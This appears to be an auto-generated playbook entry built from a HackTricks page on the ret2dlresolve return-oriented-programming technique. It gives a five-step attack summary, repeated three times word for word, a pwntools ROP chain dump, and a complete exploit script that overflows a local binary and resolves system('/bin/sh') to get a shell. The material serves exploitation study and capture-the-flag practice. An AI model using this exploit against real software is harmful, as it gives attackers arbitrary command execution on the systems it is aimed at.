# Ret2dlresolve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1EAB44A92BF95704`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/rop-return-oriented-programing/ret2dlresolve.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2dlresolve.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

1. Write fake estructures in some place 2. Set the first argument of system ($rdi = &'/bin/sh') 3. Set on the stack the addresses to the structures to call _dl_runtime_resolve 4. Call _dl_runtime_resolve 5. system will be resolved and called with '/bin/sh' as argument From the pwntools documentation, this is how a ret2dlresolve attack look like:

## Concept

1. Write fake estructures in some place 2. Set the first argument of system ($rdi = &'/bin/sh') 3. Set on the stack the addresses to the structures to call _dl_runtime_resolve 4. Call _dl_runtime_resolve 5. system will be resolved and called with '/bin/sh' as argument From the pwntools documentation, this is how a ret2dlresolve attack look like:

## Objective

Reproduce the documented solution for Ret2dlresolve and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Attack Summary
- Pure Pwntools

## Tools

python, pwntools, gdb, checksec

## Phases

### exploitation: Attack Summary

1. Write fake estructures in some place 2. Set the first argument of system ($rdi = &'/bin/sh') 3. Set on the stack the addresses to the structures to call _dl_runtime_resolve 4. Call _dl_runtime_resolve 5. system will be resolved and called with '/bin/sh' as argument From the pwntools documentation, this is how a ret2dlresolve attack look like:

```python
context.binary = elf = ELF(pwnlib.data.elf.ret2dlresolve.get('amd64'))
>>> rop = ROP(elf)
>>> dlresolve = Ret2dlresolvePayload(elf, symbol="system", args=["echo pwned"])
>>> rop.read(0, dlresolve.data_addr) # do not forget this step, but use whatever function you like
>>> rop.ret2dlresolve(dlresolve)
>>> raw_rop = rop.chain()
>>> print(rop.dump())
0x0000:         0x400593 pop rdi; ret
0x0008:              0x0 [arg0] rdi = 0
0x0010:         0x400591 pop rsi; pop r15; ret
0x0018:         0x601e00 [arg1] rsi = 6299136
0x0020:      b'iaaajaaa' 
0x0028:         0x4003f0 read
0x0030:         0x400593 pop rdi; ret
0x0038:         0x601e48 [arg0] rdi = 6299208
0x0040:         0x4003e0 [plt_init] system
0x0048:          0x15670 [dlresolve index]
```

### analysis: Pure Pwntools

You can find an example of this technique here containing a very good explanation of the final ROP chain, but here is the final exploit used:

```python
from pwn import *

elf = context.binary = ELF('./vuln', checksec=False)
p = elf.process()
rop = ROP(elf)

# create the dlresolve object
dlresolve = Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'])

rop.raw('A' * 76)
rop.read(0, dlresolve.data_addr) # read to where we want to write the fake structures
rop.ret2dlresolve(dlresolve)     # call .plt and dl-resolve() with the correct, calculated reloc_offset

log.info(rop.dump())

p.sendline(rop.chain())
p.sendline(dlresolve.payload)    # now the read is called and we pass all the relevant structures in

p.interactive()
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/rop-return-oriented-programing/ret2dlresolve.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/rop-return-oriented-programing/ret2dlresolve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
